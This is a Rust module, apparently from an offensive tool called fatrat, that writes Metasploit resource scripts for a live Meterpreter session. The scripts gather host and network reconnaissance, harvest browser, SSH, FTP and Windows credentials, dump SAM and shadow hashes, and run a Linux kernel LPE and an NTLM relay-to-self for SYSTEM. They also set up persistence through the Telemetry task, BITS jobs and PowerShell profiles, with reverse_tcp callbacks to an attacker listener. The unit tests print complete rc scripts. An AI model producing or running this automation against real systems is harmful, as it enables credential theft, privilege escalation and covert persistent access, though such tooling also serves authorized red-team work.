//! Post-exploitation resource scripts for an existing Meterpreter session.
//!
//! Every line is a fixed Metasploit command; the only parameters are a numeric session id,
//! a validated listener address and a DC IP, so nothing free-form ever reaches msfconsole
//! console input (where `!cmd` and `irb` are shell/Ruby escapes). Module paths were verified
//! against the rapid7/metasploit-framework tree on 2026-12-01.

use std::net::IpAddr;
use std::path::{Path, PathBuf};

use clap::ValueEnum;
use serde::{Deserialize, Serialize};

use crate::config::RunContext;
use crate::error::FatratError;
use crate::listener::check_name;
use crate::msfvenom::Artifact;
use crate::spec::Lhost;
use crate::verify::{self, ArtifactKind};

#[derive(Clone, Copy, Debug, PartialEq, Eq, Serialize, Deserialize, ValueEnum)]
#[serde(rename_all = "kebab-case")]
#[value(rename_all = "kebab-case")]
pub enum Platform {
    Windows,
    Linux,
    Multi,
}

#[derive(Clone, Copy, Debug, PartialEq, Eq, Serialize, Deserialize, ValueEnum)]
#[serde(rename_all = "kebab-case")]
#[value(rename_all = "kebab-case")]
pub enum PostScript {
    /// Identity and environment of the session (any platform)
    Sysinfo,
    /// Host reconnaissance: VM check, users, shares, domains, devices, USB, LNK and browser history (Windows)
    Recon,
    /// Network posture: sockets, routes, ARP sweep and ping sweep (Windows)
    Network,
    /// Privilege escalation suggestions for the session (any platform)
    Privesc,
    /// Linux privilege escalation: suggestions plus the CVE-2026-46300 kernel LPE (needs --lhost/--lport)
    PrivescLinux,
    /// Domain privilege escalation: suggestions plus NTLM relay to self for SYSTEM (needs --lhost/--lport/--rhosts DC IP)
    PrivescWindows,
    /// Move the session into a stable process without losing it (Windows)
    Migrate,
    /// Application credentials: browsers, FTP, SSH, keyrings, Windows credential collector (any platform)
    Credentials,
    /// Password hashes from SAM or /etc/shadow (Windows or Linux)
    Hashdump,
    /// Host reconnaissance for Linux: VM check, services, network, configs
    LinuxRecon,
    /// SYSTEM persistence through the Windows Telemetry scheduled task (needs --lhost/--lport)
    PersistTelemetry,
    /// SYSTEM persistence through a Microsoft BITS job (needs --lhost/--lport)
    PersistBits,
    /// Persistence through a PowerShell profile (needs --lhost/--lport)
    PersistPowershell,
}

#[derive(Clone, Debug, PartialEq, Eq, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct PostOptions {
    /// `None` targets the current session (`SESSION=-1`)
    pub session: Option<u32>,
    pub lhost: Option<Lhost>,
    pub lport: Option<u16>,
    /// Domain controller IP (only `privesc-windows` uses it)
    pub rhosts: Option<IpAddr>,
}

impl PostOptions {
    fn listener(&self, script: PostScript) -> Result<(String, String), FatratError> {
        let missing = |field: &str| FatratError::Spec {
            field: field.into(),
            value: script.name().into(),
            reason: format!("`{}` needs --lhost and --lport", script.name()),
        };
        let lhost = self
            .lhost
            .as_ref()
            .ok_or_else(|| missing("/lhost"))?
            .to_string();
        let lport = self.lport.ok_or_else(|| missing("/lport"))?;
        if lport == 0 {
            return Err(FatratError::Spec {
                field: "/lport".into(),
                value: "0".into(),
                reason: "port must be in 1..=65535".into(),
            });
        }
        Ok((lhost, lport.to_string()))
    }
}

impl PostScript {
    pub const ALL: &'static [Self] = &[
        Self::Sysinfo,
        Self::Recon,
        Self::Network,
        Self::Privesc,
        Self::PrivescLinux,
        Self::PrivescWindows,
        Self::Migrate,
        Self::Credentials,
        Self::Hashdump,
        Self::LinuxRecon,
        Self::PersistTelemetry,
        Self::PersistBits,
        Self::PersistPowershell,
    ];

    pub fn name(self) -> &'static str {
        match self {
            Self::Sysinfo => "sysinfo",
            Self::Recon => "recon",
            Self::Network => "network",
            Self::Privesc => "privesc",
            Self::PrivescLinux => "privesc_linux",
            Self::PrivescWindows => "privesc_windows",
            Self::Migrate => "migrate",
            Self::Credentials => "credentials",
            Self::Hashdump => "hashdump",
            Self::LinuxRecon => "linux_recon",
            Self::PersistTelemetry => "persist_telemetry",
            Self::PersistBits => "persist_bits",
            Self::PersistPowershell => "persist_powershell",
        }
    }

    pub fn platform(self) -> Platform {
        match self {
            Self::Sysinfo | Self::Privesc | Self::Credentials | Self::Hashdump => Platform::Multi,
            Self::LinuxRecon | Self::PrivescLinux => Platform::Linux,
            Self::Recon
            | Self::Network
            | Self::Migrate
            | Self::PrivescWindows
            | Self::PersistTelemetry
            | Self::PersistBits
            | Self::PersistPowershell => Platform::Windows,
        }
    }

    /// Whether the script changes the host (new sessions, scheduled tasks, jobs) instead of only reading it.
    pub fn intrusive(self) -> bool {
        matches!(
            self,
            Self::PrivescLinux
                | Self::PrivescWindows
                | Self::PersistTelemetry
                | Self::PersistBits
                | Self::PersistPowershell
        )
    }

    fn lines(self, opts: &PostOptions) -> Result<Vec<String>, FatratError> {
        let s = opts.session.map_or("-1".to_owned(), |id| id.to_string());
        let run = |module: &str| format!("run {module} SESSION={s}");
        let suggester =
            || format!("run post/multi/recon/local_exploit_suggester SESSION={s} Verbose=true");
        // A payload-bearing module is a module `use`, so it runs as a background job and the script continues.
        let payload_module = |module: &str,
                              payload: &str,
                              extra: &[(&str, String)]|
         -> Result<Vec<String>, FatratError> {
            let (lhost, lport) = opts.listener(self)?;
            let mut lines = vec![
                format!("use {module}"),
                format!("set SESSION {s}"),
                format!("set PAYLOAD {payload}"),
                format!("set LHOST {lhost}"),
                format!("set LPORT {lport}"),
            ];
            lines.extend(
                extra
                    .iter()
                    .map(|(key, value)| format!("set {key} {value}")),
            );
            lines.push("run -j".into());
            Ok(lines)
        };
        let mut out = Vec::new();
        let fixed = |out: &mut Vec<String>, lines: &[&str]| {
            out.extend(lines.iter().map(|line| line.replace("{s}", &s)));
        };
        match self {
            Self::Sysinfo => fixed(
                &mut out,
                &[
                    "sysinfo",
                    "getuid",
                    "getpid",
                    "pwd",
                    "run post/multi/gather/env SESSION={s}",
                ],
            ),
            Self::Recon => fixed(
                &mut out,
                &[
                    "sysinfo",
                    "getuid",
                    "run post/windows/gather/checkvm SESSION={s}",
                    "run post/windows/gather/enum_logged_on_users SESSION={s}",
                    "run post/windows/gather/enum_applications SESSION={s}",
                    "run post/windows/gather/enum_chrome SESSION={s}",
                    "run post/windows/gather/enum_shares SESSION={s}",
                    "run post/windows/gather/enum_computers SESSION={s}",
                    "run post/windows/gather/enum_domains SESSION={s}",
                    "run post/windows/gather/enum_devices SESSION={s}",
                    "run post/windows/gather/usb_history SESSION={s}",
                    "run post/windows/gather/dumplinks SESSION={s}",
                    "run post/windows/gather/enum_snmp SESSION={s}",
                    "run post/windows/gather/enum_ie SESSION={s}",
                ],
            ),
            Self::Network => {
                fixed(&mut out, &["netstat", "arp", "route"]);
                out.push(run("post/windows/gather/arp_scanner"));
                out.push(run("post/multi/gather/ping_sweep"));
            }
            Self::Privesc => {
                fixed(&mut out, &["getsystem", "getuid"]);
                out.push(suggester());
            }
            Self::PrivescLinux => {
                fixed(&mut out, &["getuid"]);
                out.push(suggester());
                out.extend(payload_module(
                    "exploit/linux/local/cve_2026_46300_fragnesia",
                    "linux/x64/meterpreter/reverse_tcp",
                    &[],
                )?);
            }
            Self::PrivescWindows => {
                fixed(&mut out, &["getsystem", "getuid"]);
                out.push(suggester());
                let rhosts = opts.rhosts.ok_or_else(|| FatratError::Spec {
                    field: "/rhosts".into(),
                    value: self.name().into(),
                    reason: "privesc-windows needs --rhosts with the domain controller IP".into(),
                })?;
                out.extend(payload_module(
                    "exploit/windows/local/ntlm_relay_2_self",
                    "windows/meterpreter/reverse_tcp",
                    &[("RHOSTS", rhosts.to_string())],
                )?);
            }
            Self::Migrate => {
                out.push(run("post/windows/manage/priv_migrate"));
                fixed(&mut out, &["sysinfo", "getpid", "getuid"]);
            }
            Self::Credentials => {
                for module in [
                    "post/multi/gather/firefox_creds",
                    "post/multi/gather/filezilla_client_cred",
                    "post/multi/gather/ssh_creds",
                    "post/linux/gather/ecryptfs_creds",
                    "post/windows/gather/credentials/credential_collector",
                    "post/windows/gather/credentials/windows_autologin",
                    "post/windows/gather/credentials/winscp",
                    "post/windows/gather/credentials/outlook",
                ] {
                    out.push(run(module));
                }
            }
            Self::Hashdump => {
                fixed(&mut out, &["getsystem"]);
                out.push(run("post/windows/gather/smart_hashdump"));
                out.push(run("post/linux/gather/hashdump"));
            }
            Self::LinuxRecon => {
                fixed(&mut out, &["sysinfo", "getuid"]);
                for module in [
                    "post/linux/gather/checkvm",
                    "post/linux/gather/enum_system",
                    "post/linux/gather/enum_network",
                    "post/linux/gather/enum_configs",
                    "post/multi/gather/env",
                ] {
                    out.push(run(module));
                }
            }
            Self::PersistTelemetry => out.extend(payload_module(
                "exploit/windows/persistence/telemetry",
                "windows/meterpreter/reverse_tcp",
                &[],
            )?),
            Self::PersistBits => out.extend(payload_module(
                "exploit/windows/persistence/bits",
                "windows/meterpreter/reverse_tcp",
                &[],
            )?),
            Self::PersistPowershell => out.extend(payload_module(
                "exploit/windows/persistence/powershell_profile",
                "windows/meterpreter/reverse_tcp",
                &[],
            )?),
        }
        Ok(out)
    }
}

pub fn render(script: PostScript, opts: &PostOptions) -> Result<String, FatratError> {
    let lines = script.lines(opts)?;
    if lines.is_empty() {
        return Err(FatratError::Spec {
            field: "/script".into(),
            value: script.name().into(),
            reason: "script has no lines".into(),
        });
    }
    let mut out = lines.join("\n");
    out.push('\n');
    Ok(out)
}

#[derive(Debug, PartialEq, Eq, Serialize, Deserialize)]
pub struct ScriptInfo {
    pub name: &'static str,
    pub platform: Platform,
    pub intrusive: bool,
    pub needs_listener: bool,
    pub needs_rhosts: bool,
}

pub fn list() -> Vec<ScriptInfo> {
    PostScript::ALL
        .iter()
        .map(|script| {
            let needs = |opts: &PostOptions| script.lines(opts).is_err();
            let base = PostOptions {
                session: None,
                lhost: None,
                lport: None,
                rhosts: None,
            };
            let with_listener = PostOptions {
                lhost: Some("127.0.0.1".parse().unwrap()),
                lport: Some(4444),
                ..PostOptions {
                    session: None,
                    lhost: None,
                    lport: None,
                    rhosts: None,
                }
            };
            ScriptInfo {
                name: script.name(),
                platform: script.platform(),
                intrusive: script.intrusive(),
                needs_listener: needs(&base) && !needs(&with_listener),
                needs_rhosts: needs(&with_listener),
            }
        })
        .collect()
}

pub fn rc_path(ctx: &RunContext, script: PostScript, name: Option<&str>) -> PathBuf {
    let name = name.unwrap_or_else(|| script.name());
    ctx.out_dir.join("post").join(format!("{name}.rc"))
}

pub fn write_rc(
    ctx: &RunContext,
    script: PostScript,
    opts: &PostOptions,
    name: Option<&str>,
) -> Result<Artifact, FatratError> {
    let path = rc_path(ctx, script, name);
    let stem = path
        .file_stem()
        .map_or_else(String::new, |s| s.to_string_lossy().into_owned());
    check_name(&stem)?;
    let dir = path.parent().expect("rc path has a parent");
    std::fs::create_dir_all(dir)?;
    let staged = dir.join(format!(
        ".{}.rc.partial",
        path.file_stem().unwrap_or_default().to_string_lossy()
    ));
    std::fs::write(&staged, render(script, opts)?)?;
    std::fs::rename(&staged, &path)?;
    let verified = verify::verify_artifact(&path, ArtifactKind::Text)?;
    Ok(Artifact {
        path,
        kind: ArtifactKind::Text,
        argv: Vec::new(),
        bytes: Some(verified.bytes),
        sha256: Some(verified.sha256),
    })
}

pub fn exists(path: &Path) -> bool {
    path.is_file()
}

#[cfg(test)]
mod tests {
    use super::*;

    fn opts() -> PostOptions {
        PostOptions {
            session: None,
            lhost: None,
            lport: None,
            rhosts: None,
        }
    }

    #[test]
    fn default_session_targets_the_current_one() {
        let rc = render(PostScript::Privesc, &opts()).unwrap();
        assert_eq!(rc, "getsystem\ngetuid\nrun post/multi/recon/local_exploit_suggester SESSION=-1 Verbose=true\n");
    }

    #[test]
    fn explicit_session_is_applied_to_every_module_line() {
        let rc = render(
            PostScript::Migrate,
            &PostOptions {
                session: Some(7),
                ..opts()
            },
        )
        .unwrap();
        assert!(rc.starts_with("run post/windows/manage/priv_migrate SESSION=7\n"));
        assert!(!rc.contains("SESSION=-1"));
    }

    #[test]
    fn session_reference_is_only_ever_a_number() {
        let all = PostOptions {
            session: Some(u32::MAX),
            lhost: Some("10.0.0.5".parse().unwrap()),
            lport: Some(4444),
            rhosts: Some("10.0.0.10".parse().unwrap()),
        };
        for script in PostScript::ALL {
            for line in render(*script, &all).unwrap().lines() {
                for token in line.split(' ') {
                    if let Some(value) = token.strip_prefix("SESSION=") {
                        assert!(value.chars().all(|c| c.is_ascii_digit()), "{line}");
                    }
                }
                assert!(!line.contains(['\r', '\0', '!']));
            }
        }
    }

    #[test]
    fn intrusive_scripts_refuse_to_render_without_their_parameters() {
        for script in [
            PostScript::PrivescLinux,
            PostScript::PersistTelemetry,
            PostScript::PersistBits,
            PostScript::PersistPowershell,
        ] {
            assert!(render(script, &opts()).is_err(), "{}", script.name());
        }
        let with_listener = PostOptions {
            lhost: Some("10.0.0.5".parse().unwrap()),
            lport: Some(4444),
            ..opts()
        };
        assert!(render(PostScript::PrivescWindows, &with_listener).is_err());
        let rc = render(PostScript::PersistTelemetry, &with_listener).unwrap();
        assert_eq!(rc, "use exploit/windows/persistence/telemetry\nset SESSION -1\nset PAYLOAD windows/meterpreter/reverse_tcp\nset LHOST 10.0.0.5\nset LPORT 4444\nrun -j\n");
    }

    #[test]
    fn domain_privesc_passes_the_dc_as_rhosts() {
        let rc = render(
            PostScript::PrivescWindows,
            &PostOptions {
                lhost: Some("10.0.0.5".parse().unwrap()),
                lport: Some(4444),
                rhosts: Some("10.0.0.10".parse().unwrap()),
                ..opts()
            },
        )
        .unwrap();
        assert!(rc.contains("set RHOSTS 10.0.0.10\n"));
        assert!(rc.contains("use exploit/windows/local/ntlm_relay_2_self\n"));
    }

    #[test]
    fn catalog_exposes_requirements() {
        let listed = list();
        assert_eq!(listed.len(), PostScript::ALL.len());
        let find = |name: &str| listed.iter().find(|s| s.name == name).unwrap();
        assert!(!find("privesc").needs_listener && !find("privesc").intrusive);
        assert!(find("persist_bits").needs_listener && find("persist_bits").intrusive);
        assert!(find("privesc_windows").needs_rhosts);
        assert_eq!(find("linux_recon").platform, Platform::Linux);
    }
}
